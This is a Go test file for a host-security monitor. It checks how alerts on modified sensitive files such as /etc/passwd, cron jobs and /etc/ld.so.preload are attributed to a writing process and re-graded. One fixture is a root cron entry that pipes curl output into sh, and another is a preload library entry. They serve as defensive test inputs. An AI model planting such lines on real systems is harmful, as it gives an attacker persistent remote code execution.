package checks

import (
	"os/user"
	"path/filepath"
	"strconv"
	"strings"
	"testing"

	"github.com/pidginhost/csm/internal/alert"
)

func TestSensitiveWriterAttribute(t *testing.T) {
	const reason = "ancestor is control panel maintenance"
	for name, tc := range map[string]struct {
		path    string
		found   alert.Severity
		writer  SensitiveWriter
		content string
		known   bool
		want    alert.Severity
	}{
		"trusted":                   {"/etc/passwd", alert.High, SensitiveWriter{0, 7, "tool", reason}, "x", true, alert.Warning},
		"not trusted":               {"/etc/passwd", alert.High, SensitiveWriter{0, 7, "tool", ""}, "x", true, alert.High},
		"not root":                  {"/etc/passwd", alert.High, SensitiveWriter{1001, 7, "tool", reason}, "x", true, alert.Critical},
		"content unknown":           {"/etc/passwd", alert.High, SensitiveWriter{0, 7, "tool", reason}, "", false, alert.High},
		"cron payload":              {"/etc/cron.d/x", alert.High, SensitiveWriter{0, 7, "tool", reason}, "* * * * * root curl x | sh\n", true, alert.High},
		"preload":                   {"/etc/ld.so.preload", alert.High, SensitiveWriter{0, 7, "tool", reason}, "/x.so\n", true, alert.High},
		"loader found by content":   {"/etc/profile.d/x.sh", alert.Critical, SensitiveWriter{0, 7, "tool", reason}, "x", true, alert.Critical},
		"already lowered":           {"/etc/passwd", alert.Warning, SensitiveWriter{0, 7, "tool", ""}, "x", true, alert.Warning},
		"already lowered, not root": {"/etc/passwd", alert.Warning, SensitiveWriter{1001, 7, "tool", ""}, "x", true, alert.Critical},
	} {
		t.Run(name, func(t *testing.T) {
			before := alert.Finding{Check: "sensitive_file_modified", Severity: tc.found, FilePath: tc.path, Details: "Class: auth"}
			f := tc.writer.Attribute(before, []byte(tc.content), tc.known)
			if f.Severity != tc.want || !strings.Contains(f.Details, "PID: 7, Comm: tool") {
				t.Fatalf("severity = %s, details %q, want %s", f.Severity, f.Details, tc.want)
			}
			if lowered := strings.Contains(f.Details, reason); lowered != (tc.want < tc.found) {
				t.Fatalf("details %q do not match the severity %s", f.Details, f.Severity)
			}
			// The PID differs every time, the change does not.
			again := tc.writer
			again.PID++
			if again.Attribute(before, []byte(tc.content), tc.known).Key() != f.Key() {
				t.Fatal("the PID is part of the identity")
			}
		})
	}
}

func TestIsOwnCrontab(t *testing.T) {
	u, err := user.Lookup("daemon")
	if err != nil {
		t.Fatal(err)
	}
	id, err := strconv.ParseUint(u.Uid, 10, 32)
	if err != nil {
		t.Fatal(err)
	}
	uid, spool := uint32(id), cronSpoolDir()
	for name, tc := range map[string]struct {
		path string
		uid  uint32
		want bool
	}{
		"own":           {filepath.Join(spool, "daemon"), uid, true},
		"other user":    {filepath.Join(spool, "daemon"), uid + 1, false},
		"root":          {filepath.Join(spool, "root"), 0, false},
		"root for user": {filepath.Join(spool, "daemon"), 0, false},
		"no such user":  {filepath.Join(spool, "nosuchusercsm"), uid, false},
		"not a crontab": {"/etc/cron.d/daemon", uid, false},
	} {
		if got := IsOwnCrontab(tc.path, tc.uid); got != tc.want {
			t.Errorf("%s: IsOwnCrontab = %v, want %v", name, got, tc.want)
		}
	}
}

func TestSensitiveWriterOversizedScheduledFinding(t *testing.T) {
	own, _ := OversizedFileFinding("crond_change", "/etc/cron.d/job", errAccountFileTooLarge)
	seen := SensitiveWriter{UID: 1001, PID: 7, Comm: "tool"}.Attribute(own, nil, false)
	seen.Check = "sensitive_file_modified"
	got := withWatcherEvidence(own, seen, false)
	if got.Check != own.Check || got.Severity != alert.Critical || !strings.Contains(got.Details, "PID: 7, Comm: tool") || strings.Count(got.Details, own.Details) != 1 {
		t.Fatalf("lost writer on oversized change: %+v", got)
	}
}

func TestSensitiveWriterUnreadReplacement(t *testing.T) {
	f := alert.Finding{FilePath: "/etc/cron.d/job", Severity: alert.Warning, Details: "Class: cron [demoted: only cron job run times changed]"}
	got := (SensitiveWriter{PID: 7, Comm: "tool", Ancestry: "panel"}).Attribute(f, nil, false)
	if got.Severity != alert.High || strings.Contains(got.Details, "demoted:") {
		t.Fatalf("an unread replacement was downgraded: %+v", got)
	}
}
